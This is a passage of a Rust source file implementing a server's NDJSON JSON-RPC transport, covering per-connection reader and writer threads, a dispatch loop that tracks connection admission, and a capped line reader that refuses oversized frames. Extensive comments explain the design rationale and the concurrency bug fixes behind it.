//! NDJSON transport: bytes in, bytes out (docs/design/server-crate.md §6, Task 7; the §6.4.3
//! reader/writer threads per server-split-plan Tasks 3 and 5; the multi-connection seam per
//! docs/design/protocol-amendments-gui.md §1.3 and docs/plans/protocol-amendments-gui-plan.md
//! Task 4).
//!
//! Everything interesting already happened in `dispatch::Server::handle_inbound` — this module
//! reads LF-delimited JSON-RPC lines on a dedicated reader thread per connection, feeds them
//! (via `Server`'s own persistent inbound channel) to `handle_inbound` on the dispatch thread,
//! and forwards every emitted frame to that connection's own dedicated writer thread, which
//! writes them back LF-delimited. It contains no `SessionStore`, no `EventLog`, and no matching
//! on `Request`'s variants or on serde's `Display` text: it may only construct the four
//! envelope-level errors (`-32700`/`-32600`/`-32601`/`-32602`) that arise from a line failing
//! to parse before it ever becomes a `ClientMessage`, classifying structurally via
//! `Request::is_known_method` (spec §6.3).
//!
//! **The reader's own line-length cap (Task 14, spec §2.4, Open Question Q9).** The reader
//! thread refuses — WITHOUT fully buffering — any single line over [`MAX_FRAME_BYTES`], and
//! resynchronises at the next `\n`, the same "one bad line must not kill the session" invariant
//! every other malformed-line case already documents. This is layered BELOW, and distinct from,
//! `dispatch::dispatch_put_blob`'s pre-decode encoded-length check (review-3 Finding 6): that
//! check refuses an oversized `blob/put` payload's `data` field after the line has already been
//! parsed into a `ClientMessage`; this cap refuses an oversized LINE before it is ever buffered
//! in full, for every method, not only `blob/put` (Q9's named cost).
//!
//! **Three primitives, and `serve` is one connection's worth of them (plan Task 4):**
//! [`spawn_connection`] starts one connection's reader/writer thread pair and announces it on
//! `Server`'s inbound channel; [`dispatch_loop`] drains that channel on the caller's own
//! thread, over however many connections are announced on it; [`Server::inbound_sender`] is
//! the clonable `Sender` every connection needs to announce itself on. `serve` spawns exactly
//! one connection and runs `dispatch_loop` to serve it alone — the N=1 case of the same
//! machinery a future multi-connection listener (the `gateway` crate) drives directly.
//!
//! **The termination contract changed, and the change is the point.** Before this task, the
//! dispatch loop ended when its inbound channel closed — true only because `Server` held no
//! `Sender` of its own, so the one connection's reader dropping its `Sender` at EOF was the
//! last one standing. `Server` now retains a permanent `Sender` (`Server::inbound_sender`
//! hands out clones of it), so the channel never closes on its own — [`dispatch_loop`] instead
//! returns once the connection SET becomes empty: every connection that was ever `Connected`
//! has since sent `Disconnected`. This is spec §1.8's predicate ("the connection set is now
//! empty") applied to the loop rather than to a turn, and it preserves `serve`/`serve_stdio`
//! exactly: one connection, reader EOF, `Disconnected`, set empty, `dispatch_loop` returns.
//! `ConnectionId::LOCAL` — the identity `Server::handle`/`handle_emit` use, and the one
//! `serve`'s own connection is tagged with too, so a handshake (and any subscription) started
//! on one `serve` call is still there on the next one over the same `Server` — is a permanent
//! member of the registry by construction (`Connections`, docs/design/protocol-amendments-gui.md
//! §1.3's Fix 5) and therefore never counts toward emptiness on its own; `Connections::is_idle`
//! is what actually implements the predicate, and it tracks `LOCAL`'s live/dead state
//! separately from its permanent registry row for exactly this reason.

use std::io::{BufRead, Write};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, mpsc};
use std::thread::{Scope, ScopedJoinHandle};

use hephaestus_protocol::{ClientMessage, Request, RequestId, RpcError, ServerMessage};

use crate::controls::Inbound;
use crate::dispatch::Server;
use crate::subscriptions::ConnectionId;

/// The `--method-log` observer type [`spawn_connection`] accepts — named (clippy's
/// `type_complexity` lint) so both this crate and `gateway::Listener::set_method_log` share one
/// spelling rather than repeating the trait object inline (web-client-plan.md Task 2/W4a).
pub type MethodLogObserver = Arc<dyn Fn(&str) + Send + Sync>;

/// What can go wrong serving a connection: only IO, since a malformed line is handled inline
/// (see [`read_message`]) rather than aborting the loop.
#[derive(Debug)]
pub enum ServeError {
    /// Reading from `input` or writing to `output` failed. Notably, a client closing the
    /// connection mid-session surfaces here as `std::io::ErrorKind::BrokenPipe` on the next
    /// write — the eventual `main` should map that (`EPIPE`) to a clean process exit rather
    /// than an error report, since "the other end hung up" is an ordinary way for a client to
    /// be done, not a transport failure.
    Io(std::io::Error),
}

impl std::fmt::Display for ServeError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            ServeError::Io(e) => write!(f, "transport IO error: {e}"),
        }
    }
}

impl std::error::Error for ServeError {
    fn source(&self) -> Option<&(dyn std::error::Error + 'static)> {
        match self {
            ServeError::Io(e) => Some(e),
        }
    }
}

/// Reads NDJSON-framed JSON-RPC messages from `input`, dispatches each through `server`, and
/// forwards every resulting frame to a writer thread that writes it to `output` — one frame
/// per line, flushed per frame. Returns `Ok(())` when `input` reaches EOF — one client per
/// call (spec §6.1, Q1); there is no reconnect or multiplexing here.
///
/// A line that fails to parse becomes an error frame (see [`read_message`]) instead of a
/// fatal error: one bad line must not kill the session. Only an IO failure ends the loop
/// early.
///
/// **The §6.4.3 split, writer half:** the writer thread owns `W` and drains
/// an unbounded `std::sync::mpsc` channel through [`write_message`], exiting when the channel
/// closes (dispatch done: no sentinel, no flag — the dropped `Sender` IS the shutdown signal,
/// after every queued frame drains) or when a write fails (client hung up: `BrokenPipe`).
/// Dispatch — this function's own thread — observes a dead writer as a failed `send` and
/// stops reading cleanly; the writer's IO error is then surfaced as [`ServeError::Io`]
/// exactly as the old inline write reported it (and `EPIPE` keeps its documented
/// map-to-clean-exit guidance at the caller). The channel is deliberately UNBOUNDED
/// (spec §6.4.3): a bounded channel full on a slow-reading client would block dispatch
/// mid-turn, recreating the §6.1 deadlock one layer down; one local client (Q1) makes the
/// memory bound acceptable. `std::thread::scope` keeps borrowed readers/writers usable, and
/// `Server` itself never crosses a thread — dispatch runs right here on the caller's thread,
/// so `SessionStore`'s single-writer-by-type property (§2.3) is untouched.
///
/// **The reader thread (spec §6.4.3, server-split-plan Task 5):** a second scoped thread owns
/// `R` and runs [`parse_line`] — nothing else: it sends `Inbound::Frame` /
/// `Inbound::Malformed` down one channel, both tagged `ConnectionId::LOCAL`
/// (docs/design/protocol-amendments-gui.md §1.3, plan Task 3 — this function serves exactly
/// one connection, so every frame it constructs names the same one), constructs no other
/// frame, and drops its `Sender` at EOF (the dropped `Sender` IS the EOF signal — no
/// sentinel). Dispatch — still this
/// function's own thread, `Server` never crossing a thread boundary — loops: pop the deferred
/// queue, else block on `recv`. Every `Server` runs this loop through its own `ControlInbox`
/// (unconditionally since server-collapse-plan.md Task 2 — `Server::next_inbound` delegates to
/// it directly, no longer choosing between an inbox and a serve-local channel), so a turn's
/// boundary poll drains the SAME channel mid-turn: control frames are consumed at the turn's
/// seams and every other frame is deferred, answered in arrival order after the turn
/// (spec §6.4.4).
///
/// The old single-loop module doc named two preconditions; both are HISTORICAL now — resolved
/// by the split, recorded so their disappearance is legible:
///
/// 1. ~~`handle` never blocks~~ — **resolved by the reader thread (Task 5)**: reading happens
///    on the reader thread and frames queue in the channel while dispatch blocks inside
///    `handle_emit`. What consumes them mid-turn is the control inbox's boundary poll
///    (Tasks 6–8) and the approval wait (`ChannelApprover`, Task 10) — so `turn/steer`,
///    `turn/interrupt`, and `approval/respond` make progress against a running turn instead
///    of deadlocking, and production servers advertise them served (spec §6.4.6, Task 9).
/// 2. ~~Every notification originates from a client request~~ — **resolved by the writer
///    thread**: emitted frames leave through the channel without waiting for the client to
///    read, so a client that pipelines requests before reading responses can no longer
///    deadlock this loop against a full OS pipe buffer, and mid-turn appends (spec §6.4.2)
///    reach the wire while `handle_emit` is still running.
///
/// One connection's reader and writer threads (plan Task 4), plus a clone of its own writer
/// sender — `serve` still needs that clone directly, for `Server::attach_control_writer`
/// (mid-turn control acks and `ConnectionId::LOCAL`'s own fan-out sink, exactly as before this
/// task; see that method's own doc for why it is widened rather than retired).
pub struct SpawnedConnection<'s> {
    /// This connection's own writer sender — the same one carried on its `Connected` frame.
    pub writer: mpsc::Sender<ServerMessage>,
    reader: ScopedJoinHandle<'s, Result<(), std::io::Error>>,
    writer_thread: ScopedJoinHandle<'s, Result<(), std::io::Error>>,
}

impl SpawnedConnection<'_> {
    /// Joins both threads and folds their results into one `ServeError`, in the precedence
    /// `serve` has always used: the reader's own error first, then the writer's — `BrokenPipe`
    /// keeps `ServeError::Io`'s documented map-to-clean-exit guidance at the caller.
    ///
    /// `pub` (round 3A packet, defect 3): `gateway::Listener::run`'s relay thread used to call
    /// `spawn_connection` with no binding at all, so this method was never reachable from
    /// there and every reader/writer `io::Error` for a gateway connection was silently
    /// dropped. `ServeError` is already `pub`, so widening this one method is what lets a
    /// second crate report what `serve` always could — the reaper thread `Listener::run` now
    /// spawns per connection is the new caller.
    pub fn join(self) -> Result<(), ServeError> {
        let SpawnedConnection {
            writer,
            reader,
            writer_thread,
        } = self;
        // The writer thread exits once every `Sender` clone onto its channel is gone
        // (`frame_rx.recv()` returning `Err`) — and this struct's OWN `writer` field is one
        // such clone. Destructuring `self` above (rather than joining through `self.field`,
        // which leaves the whole of `self` — including this clone — alive for the entire
        // duration of the call) and dropping it explicitly here, before blocking on either
        // join, is what lets the writer thread ever observe the channel closing.
        drop(writer);
        let writer_result = writer_thread
            .join()
            .expect("the writer thread must not panic");
        let reader_result = reader.join().expect("the reader thread must not panic");
        reader_result.map_err(ServeError::Io)?;
        writer_result.map_err(ServeError::Io)
    }
}

/// The largest single NDJSON line the reader thread will fully buffer before refusing it (Task
/// 14, spec §2.4, Open Question Q9 — reviewed as its own change rather than folded into
/// Amendment B). PROVENANCE, spec §2.4's derivation, copied not paraphrased: base64 inflates
/// `crate::blob::MAX_BLOB_BYTES` (12 MiB) by 4/3 (16 MiB) for the wire encoding, plus slack for
/// the JSON-RPC envelope around it; 20 MiB is that with room to spare.
///
/// **Layered below `dispatch::dispatch_put_blob`'s pre-decode encoded-length check** (review-3
/// Finding 6, `dispatch.rs`'s own `max_encoded_len` comment there) — cited, not duplicated: that
/// check refuses an oversized `blob/put` payload's `data` field after the line has already been
/// parsed into a `ClientMessage`; this cap refuses an oversized LINE, before it is ever buffered
/// in full, for every method, `blob/put` included but not exclusively.
///
/// **Q9's honest cost:** this cap applies to *every* method, so a pathologically large
/// `log/append` batch that works today would start being refused. That is almost certainly
/// right — an unbounded allocation reachable from one line of input is a defect under a
/// listener — but it is a behaviour change to a shipped path, which is why Q9 asked for it to be
/// reviewed on its own rather than folded into the image amendment.
pub const MAX_FRAME_BYTES: usize = 20 * 1024 * 1024;

/// Like `BufRead::read_until(b'\n', buf)`, but refuses to grow `buf` past `cap` bytes (Task 14).
/// Once appending the next chunk would push `buf` over `cap`, this stops copying bytes into
/// `buf` for the REST of the line — it does not stop reading them: every byte up to the
/// terminating `\n` (or EOF) is still consumed from `input` and counted, so the line is fully
/// resynchronised past and its true length is still reported, but `buf` itself never holds more
/// than `cap` bytes. This is what makes an over-cap line refusable WITHOUT an unbounded
/// allocation — the entire point (Task 14's own text).
///
/// Returns `(total_bytes_read, over_cap)`: `total_bytes_read` matches what `read_until` would
/// have returned (0 only at genuine EOF with nothing left to read), and `over_cap` is `true`
/// exactly when `buf` does not hold the whole line. Same contract as `read_until` otherwise:
/// callers clear `buf` before each call.
fn read_line_capped<R: BufRead + ?Sized>(
    input: &mut R,
    buf: &mut Vec<u8>,
    cap: usize,
) -> std::io::Result<(usize, bool)> {
    let mut total = 0usize;
    let mut over_cap = false;
    loop {
        let available = input.fill_buf()?;
        if available.is_empty() {
            // Genuine EOF: nothing left, on this call or any future one.
            return Ok((total, over_cap));
        }
        let (chunk, found_newline) = match available.iter().position(|&b| b == b'\n') {
            Some(pos) => (&available[..=pos], true),
            None => (available, false),
        };
        let chunk_len = chunk.len();
        if !over_cap {
            if buf.len() + chunk_len <= cap {
                buf.extend_from_slice(chunk);
            } else {
                // From here on this line is over cap: stop copying into `buf` (the point of
                // this function), but keep consuming and counting below so the line is still
                // fully resynchronised past and its true length still reported.
                over_cap = true;
            }
        }
        total += chunk_len;
        input.consume(chunk_len);
        if found_newline {
            return Ok((total, over_cap));
        }
    }
}

/// Spawns one connection's reader and writer thread pair onto `scope`, and announces it on
/// `inbound_tx` (spec §1.3's Ruling A1; plan Task 4). Sends `Inbound::Connected { connection,
/// writer }` synchronously, on the CALLER's own thread, before either spawned thread starts —
/// "first and exactly once", guaranteed ahead of any `Frame`/`Malformed` the reader thread
/// could otherwise race it with, because the reader does not exist yet when this send happens.
/// The reader thread then feeds `Frame`/`Malformed` down `inbound_tx` exactly as `serve` always
/// has (now tagged `connection` instead of always `ConnectionId::LOCAL`), and sends
/// `Inbound::Disconnected { connection }` at EOF, keeping the SAME deterministic shutdown order
/// the pre-Task-4 single loop documented: the `Sender` drops before `R` is released, so a test
/// double's `Drop` (`EofFlagged`, below) still fires only once every frame this thread read is
/// visible to dispatch.
///
/// **`pending`, added for the second-client regression fix (round 3 packet, defect 2).**
/// Incremented by one right here, before anything else this function does — before the
/// `Connected` send below, before either thread is spawned. Paired with [`dispatch_loop`]'s own
/// decrement, which runs only once it actually *receives* the `Connected` frame this call
/// guarantees to enqueue. `Connections::is_idle` (`dispatch.rs`) only reflects who is
/// currently *registered*, and registration happens inside `handle_inbound`, one full
/// `dispatch_loop` iteration after this send — so between this send and that iteration, the
/// connection set can read empty while a `Connected` (and, if the reader thread is fast, a
/// `Frame` right behind it) is already sitting in the channel. `pending` closes that gap
/// without `Server` needing to expose a non-blocking receive it does not have today: a caller
/// admitting several connections (`gateway::Listener::run`'s relay thread) shares ONE `pending`
/// across every `spawn_connection` call, on the SAME channel `dispatch_loop` already reads —
/// never a second channel to select over.
pub fn spawn_connection<'s, R, W>(
    scope: &'s Scope<'s, '_>,
    connection: ConnectionId,
    inbound_tx: mpsc::Sender<Inbound>,
    // Deliberately NOT `&'s AtomicUsize`: `Scope<'scope, 'env>` is invariant in `'scope` (std's
    // own doc), so tying this reference to the SAME `'s` as `scope` over-constrains it —
    // `pending` is only ever touched synchronously, right here in this function's own body
    // (never inside a `scope.spawn(move || ..)` closure), so an ordinary, independently-elided
    // borrow is both sufficient and what keeps this callable from inside a `thread::scope`
    // closure where `pending` lives in the enclosing (`'env`) frame.
    pending: &AtomicUsize,
    input: R,
    output: W,
    // The wire-side half of Task 18's coverage checklist (web-client-plan.md Task 2/W4a's
    // `--method-log`): called once, synchronously, in this connection's own reader thread, for
    // every line that carries a `method` string — REGARDLESS of whether that line goes on to
    // become a served `Inbound::Frame` or a refused `Inbound::Malformed` (unknown method,
    // invalid params, wrong `jsonrpc`). `None` on every production path except a caller that
    // explicitly wires one (`gateway::Listener::set_method_log`); `transport::serve` itself
    // always passes `None`. `Arc`, not `Box`, because a listener admitting several connections
    // clones the SAME observer into every `spawn_connection` call.
    method_log: Option<MethodLogObserver>,
) -> SpawnedConnection<'s>
where
    R: BufRead + Send + 's,
    W: Write + Send + 's,
{
    // First statement, deliberately: see this function's own doc for why nothing fallible may
    // run between "this connection is being admitted" and `pending` reflecting it.
    pending.fetch_add(1, Ordering::AcqRel);

    let (frame_tx, frame_rx) = mpsc::channel::<ServerMessage>();

    // Ruling A1: "first and exactly once", sent HERE — synchronously, on the caller's thread,
    // before the reader thread (the only other source of frames for this connection) is even
    // spawned, so no interleaving with a `Frame`/`Malformed` is possible. Best-effort: a
    // dispatch side that has already stopped listening (unreachable in practice — `Server`
    // always retains its own `Sender` clone, so this can only fail if `Server` itself was
    // already dropped) is not this function's problem to report.
    //
    // **Sent BEFORE the writer thread is spawned, not after (round 3A packet, defect 4,
    // PROBE J2).** `scope.spawn` is the one fallible step in this function — it panics on OS
    // thread-spawn failure — and it used to run between the `pending` increment above and
    // this send, contradicting the increment's own doc ("nothing fallible may run between
    // 'this connection is being admitted' and `pending` reflecting it"). A panic there, before
    // this fix, unwound out of `spawn_connection` having never sent `Connected` at all:
    // `pending` stayed incremented forever with no `Connected` that could ever match it, and
    // [`dispatch_loop`] blocked on its next receive forever waiting for one (measured: PROBE
    // J2, "pending incremented but no `Connected` ever sent -> blocks forever"). Moving this
    // send ahead of both thread spawns closes it: `pending`'s increment is now always matched
    // by an already-enqueued `Connected` before either `scope.spawn` call runs, so a panic in
    // either one unwinds this function without leaving `pending` unmatched — the connection's
    // writer channel is simply dead on arrival (`frame_rx` dropped with the unspawned
    // closure), which `handle_inbound` already treats as an ordinary failed send (eviction),
    // not a hang.
    let _ = inbound_tx.send(Inbound::Connected {
        connection,
        writer: frame_tx.clone(),
    });

    // The writer thread: owns `W`, drains the channel, one `write_message` (flush included)
    // per frame. Exits on channel close (every `Sender` clone gone — `Connections`'s own
    // registration is the last one to let go, on eviction) or the first write error.
    let writer_thread = scope.spawn(move || -> Result<(), std::io::Error> {
        let mut output = output;
        while let Ok(frame) = frame_rx.recv() {
            write_message(&mut output, &frame)?;
        }
        Ok(())
    });

    // The reader thread (spec §6.4.3): owns `R`, runs `parse_line` and NOTHING else — it
    // constructs only the four envelope-level errors and never any other frame.
    let reader = scope.spawn(move || -> Result<(), std::io::Error> {
        let mut input = input;
        let mut buf: Vec<u8> = Vec::new();
        let result = loop {
            buf.clear();
            // `read_line_capped` (Task 14), not `read_until`/`read_line`: `read_line` requires
            // the bytes to be valid UTF-8 and returns `Err(InvalidData)` otherwise, which would
            // kill the whole session over one mangled line — the exact "one bad line must not
            // kill the session" invariant this module documents. Reading raw bytes and
            // validating them ourselves (strictly, spec §6.3 — never `from_utf8_lossy`) keeps
            // the stream recoverable: a non-UTF-8 line becomes a normal `-32700` and the next
            // line still reads fine. `read_line_capped` additionally refuses to buffer a line
            // past `MAX_FRAME_BYTES` — see its own doc and `MAX_FRAME_BYTES`'s.
            let (bytes_read, over_cap) =
                match read_line_capped(&mut input, &mut buf, MAX_FRAME_BYTES) {
                    Ok(result) => result,
                    Err(e) => break Err(e),
                };
            if bytes_read == 0 {
                break Ok(());
            }
            if over_cap {
                // Refused WITHOUT being buffered — `buf` holds at most `MAX_FRAME_BYTES` bytes
                // of this line, never the whole oversized line (`read_line_capped`'s own
                // guarantee). `bytes_read` is the line's true length regardless, so the client
                // is told exactly how far over the cap it went. `read_line_capped` already
                // consumed through the terminating `\n` (or EOF), so the NEXT iteration starts
                // a fresh line — resynchronised, same as every other refused line here.
                let inbound = Inbound::Malformed {
                    connection,
                    id: None,
                    error: RpcError::frame_too_large(format!(
                        "line is {bytes_read} bytes, exceeding the {MAX_FRAME_BYTES}-byte \
                         MAX_FRAME_BYTES limit"
                    )),
                };
                if inbound_tx.send(inbound).is_err() {
                    break Ok(());
                }
                continue;
            }
            let text = match std::str::from_utf8(&buf) {
                Ok(text) => text,
                Err(_) => {
                    let inbound = Inbound::Malformed {
                        connection,
                        id: None,
                        error: RpcError::parse_error("line is not valid UTF-8"),
                    };
                    if inbound_tx.send(inbound).is_err() {
                        break Ok(());
                    }
                    continue;
                }
            };
            let text = text.trim_end_matches(['\n', '\r']);
            if text.trim().is_empty() {
                // NDJSON convention: a blank line carries no frame and is not a protocol
                // error — skip it silently rather than answering a spurious `-32700`.
                continue;
            }

            let (id, method, parsed) = parse_line(text);
            if let Some(observer) = method_log.as_deref()
                && let Some(method) = method.as_deref()
            {
                observer(method);
            }
            let inbound = match parsed {
                Ok(msg) => Inbound::Frame { connection, msg },
                Err(error) => Inbound::Malformed {
                    connection,
                    id,
                    error,
                },
            };
            if inbound_tx.send(inbound).is_err() {
                // Dispatch stopped listening — nothing left to feed. Unreachable in practice
                // (see the `Connected` send above), kept as a graceful stop rather than an
                // `.expect` in case it ever is.
                break Ok(());
            }
        };
        // `Disconnected` before dropping the sender, and the sender before `R` is released —
        // the SAME explicit order the pre-Task-4 single loop used, preserved so
        // `EofFlagged::drop` (below) still fires only once dispatch has definitely seen this
        // connection's EOF.
        let _ = inbound_tx.send(Inbound::Disconnected { connection });
        drop(inbound_tx);
        drop(input);
        result
    });

    SpawnedConnection {
        writer: frame_tx,
        reader,
        writer_thread,
    }
}

/// The dispatch loop, on the caller's own thread — `Server` never crosses a thread boundary
/// (spec §6.4.3; plan Task 4). Pops the deferred queue, else blocks on `Server`'s own
/// persistent inbound channel; returns once the connection set becomes idle AND `pending` reads
/// zero (this module's own doc explains why "the channel closed" stopped being the signal; see
/// below for why `connections_idle()` alone stopped being sufficient too). Every frame
/// `handle_inbound` produces is routed and, on a failed send, evicted inside `Server` itself
/// (spec §1.11) — this loop does not need to know, or care, which connection any given frame
/// belongs to.
///
/// **`pending` — round 3 packet, defect 2, "dispatch_loop drops already-queued work,
/// deterministically".** `Connections::is_idle()` answers "is anyone CURRENTLY REGISTERED",
/// not "is there more already queued" — and registration happens inside `handle_inbound`, a
/// full iteration after [`spawn_connection`] enqueues `Connected`. Measured consequence before
/// this fix: connection 1 connects then disconnects; connection 2's `Connected` AND its first
/// `Frame` are already queued behind connection 1's `Disconnected` (not a race — reproduced by
/// queuing all four before this loop ever ran); `connections_idle()` read `true` the instant
/// connection 1 was evicted, and the loop returned having never looked at connection 2's
/// already-queued frames. Every real caller in this crate now shares one `pending: AtomicUsize`
/// between every [`spawn_connection`] call it makes and this loop: `spawn_connection`
/// increments it before doing anything else, this loop decrements it the moment it actually
/// *receives* (not merely handles) the matching `Connected`. `pending == 0` is therefore true
/// only once every outstanding `spawn_connection` call has been accounted for, and the
/// termination check below reads BOTH conjuncts, every time, never `connections_idle()` alone.
///
/// **The decrement saturates, it does not wrap (round 3A packet, defect 2, PROBE H).** A stray
/// `Connected` — see the second degenerate edge below — carries no matching increment, so a
/// plain `fetch_sub` on an already-zero `pending` wrapped `AtomicUsize` to `usize::MAX`;
/// `pending == 0` was then never true again and this loop blocked forever (measured: PROBE H,
/// "returned=false pending=18446744073709551615 -> WEDGED FOREVER"). The fix below floors the
/// decrement at zero instead. This does not make a stray `Connected` free — it can still steal
/// a decrement a REAL admission was counting on, delaying (never permanently blocking) this
/// loop's return by however long that admission's own `Connected` takes to arrive — but a
/// delay bounded by an already-in-flight admission is a different failure class than an
/// unbounded wedge, and closing the delay too needs the same non-blocking receive named below.
///
/// **Two degenerate edges, now three** (this function takes no connection of its own, so a
/// direct caller — today only this module's own tests — can drive it with a bare `Server` and
/// hand-built `Inbound` values, bypassing the `pending` discipline every real caller upholds):
/// - **Called with `pending` at 0 and the connection set already idle:** returns `Ok(())`
///   immediately, without calling `next_inbound()` even once. This is deliberate, and is what
///   closes the OTHER historical failure mode ("never receives a `Connected`" used to block
///   forever, unbounded — the blocking receive below has no timeout; `Server` exposes none).
///   The only way to never hang waiting for something that will never arrive is to not start
///   waiting when nothing is, honestly, outstanding. Every real caller (`serve`,
///   `gateway::Listener::run`) upholds the precondition this relies on by incrementing
///   `pending` (via `spawn_connection`) before this function can ever be reached.
/// - **A `Disconnected`, `Frame`, or `Malformed` arrives for a connection nobody ever admitted
///   through `spawn_connection`** — a stray direct `send` on the `pub` `Server::inbound_sender`.
///   None of the three touch `pending`, so this is indistinguishable, from in here, from
///   genuine idleness: `connections_idle()` reads `true`, `pending` reads `0`, and the loop
///   returns just after handling it. The frame is not lost — `Server` retains its own inbound
///   `Sender` for its entire lifetime (Amendment 3), so the channel never closes, and this
///   stray frame is simply the first thing the NEXT `dispatch_loop` call drains — but
///   "eventually" is the best this fix gives it. **This claim does NOT extend to a stray
///   `Connected`** — see the saturating-decrement paragraph above and the phantom-registration
///   edge below, both of which exist precisely because a stray `Connected` is not this
///   innocuous. Closing this edge fully needs `Server` to expose a non-blocking receive it
///   does not have today: `InboundChannel::try_recv`/`recv_timeout` already exist
///   (`crates/server/src/controls.rs:134,139`) but are private to that module, and
///   `Server::next_inbound` threads through only the blocking `recv`. That is a
///   `dispatch.rs`/`controls.rs` change, outside this fix's scope.
/// - **A `Disconnected` for some id arrives BEFORE that id's own `Connected` does (round 3A
///   packet, defect 4, PROBE J1)** — again only reachable via a direct, hand-built `Inbound`
///   sequence: `spawn_connection` guarantees its `Connected` "first and exactly once", strictly
///   before that same connection's reader thread could ever produce its own `Disconnected`, so
///   no real caller can ever present this ordering for one id. Left unguarded, the `Connected`
///   that follows re-registers the id in `Connections` as an ordinary live connection with
///   nothing left that will ever send a matching real `Disconnected` for it —
///   `connections_idle()` then never reads `true` again and this loop blocks on
///   `next_inbound()` forever (measured: PROBE J1, "registers a phantom, blocks forever"; at
///   commit 1f1a82d, before `dispatch_loop` existed, the identical input returned promptly).
///   `disconnected_without_a_connect` below closes this for any ordering this ONE call
///   observes, by refusing to hand such a `Connected` to `handle_inbound` at all. It is
///   deliberately scoped to a single call, not `Server`'s own lifetime: closing the identical
///   pattern across separate `dispatch_loop` calls would need a tombstone inside `Connections`
///   itself (`dispatch.rs`), outside this fix's scope for the same reason as the edge above.
pub fn dispatch_loop(server: &mut Server, pending: &AtomicUsize) -> Result<(), ServeError> {
    // See "a `Disconnected` for some id arrives BEFORE that id's own `Connected` does" above.
    // `BTreeSet`, not `HashSet` (this repo's own determinism convention) — and unneeded for
    // determinism here regardless, since nothing about iteration order over this set is ever
    // observed, but there is no reason to reach for the one collection type this codebase
    // otherwise never uses.
    let mut disconnected_without_a_connect: std::collections::BTreeSet<ConnectionId> =
        std::collections::BTreeSet::new();
    loop {
        // concurrent-turns-plan.md Task 3c (review finding 5, "the undrained channel IS a
        // hang" — Amendment 7 finding 6 had called the un-widened gap "harmless in this
        // process's memory"; it is a permanently blocked OS thread instead, the moment a real
        // caller threads its turns, which `transport::serve` now does unconditionally,
        // `Server::enable_turn_threads`'s own doc). `server.turns_idle()` joins the existing
        // two-conjunct check: returning while a turn thread is still live would leave that
        // thread's NEXT `TurnSink::send` queuing an `Inbound::Store` nobody will ever drain —
        // `reply_tx` stays alive inside the queued message, which `Server`'s own `Receiver`
        // keeps alive, so `RecvError` never fires and the turn thread blocks forever, leaking
        // its whole `Agent`. Vacuously `true` on every inline-only path (`self.turns` stays
        // empty there — `Server.turn_threads`'s own doc), so this changes nothing for a caller
        // that never threads.
        if server.connections_idle() && server.turns_idle() && pending.load(Ordering::Acquire) == 0
        {
            break;
        }
        let Some(inbound) = server.next_inbound() else {
            // Unreachable while `server` is alive (it always retains a `Sender` clone,
            // Amendment 3) — kept as a graceful stop, matching `next_inbound`'s own `Option`
            // return, rather than an `.expect` that would turn an already-impossible case into
            // a panic instead of simply ending the loop.
            break;
        };
        match &inbound {
            Inbound::Connected { connection, .. } => {
                // Paired with `spawn_connection`'s increment — see this function's own doc.
                // Must run before `handle_inbound` consumes `inbound` by value, just below —
                // true of every `Connected`, phantom or not: `pending` counts outstanding
                // admissions, `disconnected_without_a_connect` guards registration, and a
                // stray `Connected` still owes `pending` a decrement even when it owes
                // `Connections` nothing (`fetch_update` floors at zero rather than wrapping —
                // see this function's own doc).
                let _ = pending.fetch_update(Ordering::AcqRel, Ordering::Acquire, |p| {
                    Some(p.saturating_sub(1))
                });
                if disconnected_without_a_connect.remove(connection) {
                    // A phantom: this exact id was reported disconnected earlier IN THIS
                    // CALL, with nothing in between that could have been a real, matching
                    // admission. Do not hand it to `handle_inbound` — registering it would
                    // recreate PROBE J1's hang with no way for this loop to ever see it leave
                    // again.
                    continue;
                }
            }
            Inbound::Disconnected { connection } => {
                disconnected_without_a_connect.insert(*connection);
            }
            // concurrent-turns-plan.md Task 2: a `StoreOp` carries no admission-tracking
            // information `pending`/`disconnected_without_a_connect` care about — the same
            // reason `Frame`/`Malformed` are a no-op here. concurrent-turns-plan.md Task 3:
            // `TurnFinished` is the identical story one turn-runner-thread-lifecycle event
            // later — it names no connection at all.
            //
            // The T3a brief: `Ask`/`AskTimedOut` are a turn thread's question and its timeout
            // report — the same story as `Store`, naming no connection at all.
            Inbound::Frame { .. }
            | Inbound::Malformed { .. }
            | Inbound::Store(..)
            | Inbound::TurnFinished { .. }
            | Inbound::Ask { .. }
            | Inbound::AskTimedOut { .. } => {}
        }
        server.handle_inbound(inbound);
    }
    Ok(())
}

/// RAII panic-safety guard (Fix 3, re-expressed for plan Task 4): on drop — an explicit
/// `drop(..)` on the ordinary path, or ordinary stack unwinding when a dispatch-thread panic
/// passes through `serve`'s scope — unconditionally tears down everything ONE `serve` call's
/// own connection could be holding the writer thread's `frame_rx.recv()` open with:
/// `Server::detach_control_writer` (the control-ack and `LOCAL`-fan-out writers) AND this
/// connection's own `Connections` registration (`Inbound::Disconnected`'s own handling, which
/// the ordinary path already triggers via the reader thread's own EOF send — calling it again
/// here is a harmless no-op then, and the ONLY thing that closes the panic path, where
/// `dispatch_loop` never reached that frame at all).
///
/// **The hazard this closes.** `std::thread::scope` always joins its spawned threads before
/// letting a panic in its own closure continue propagating — so on a dispatch-thread panic, the
/// writer thread's `frame_rx.recv()` would otherwise block on every `Sender` clone this
/// connection's `Connected` frame handed out (`Server::local_writer`, `ControlInbox::writer`,
/// `Connections`'s own registry entry) — all reachable only through `*server`, a borrowed, not
/// owned, value the panicking closure's own local-variable unwind does not touch — surviving
/// the unwind and never closing the channel. `std::thread::scope` then blocks forever inside
/// its own join, and `serve` (and whatever called it) hangs rather than returning an error or
/// letting the panic propagate. Measured with a 5-second watchdog before the original Fix 3:
/// `serve` never settled. See `tests::a_panicking_dispatch_lets_serve_return_rather_than_hang`.
///
/// **Why a `Deref`/`DerefMut` wrapper instead of a closure-based guard.** A closure-based guard
/// shaped like `crates/gateway/src/lib.rs`'s `OnDrop<F: FnOnce()>` — this repo's idiom for
/// exactly this shape of problem, until protocol-amendments-gui-plan.md Task 4 deleted its only
/// call site along with the busy flag it guarded — would need `server` to depend on `gateway`
/// (`scripts/check_boundaries.py` forbids it) just to reach a same-shaped private type.
/// Reimplementing that shape here literally (a closure capturing
/// `server: &mut Server` for later invocation) does not typecheck: `dispatch_loop` calls
/// `server.next_inbound()`/`server.handle_inbound(..)` — further mutable uses — for its entire
/// duration, which would conflict with a guard closure holding its OWN exclusive borrow of the
/// same `&mut Server` open across that whole span. A `Deref`/`DerefMut` wrapper makes the guard
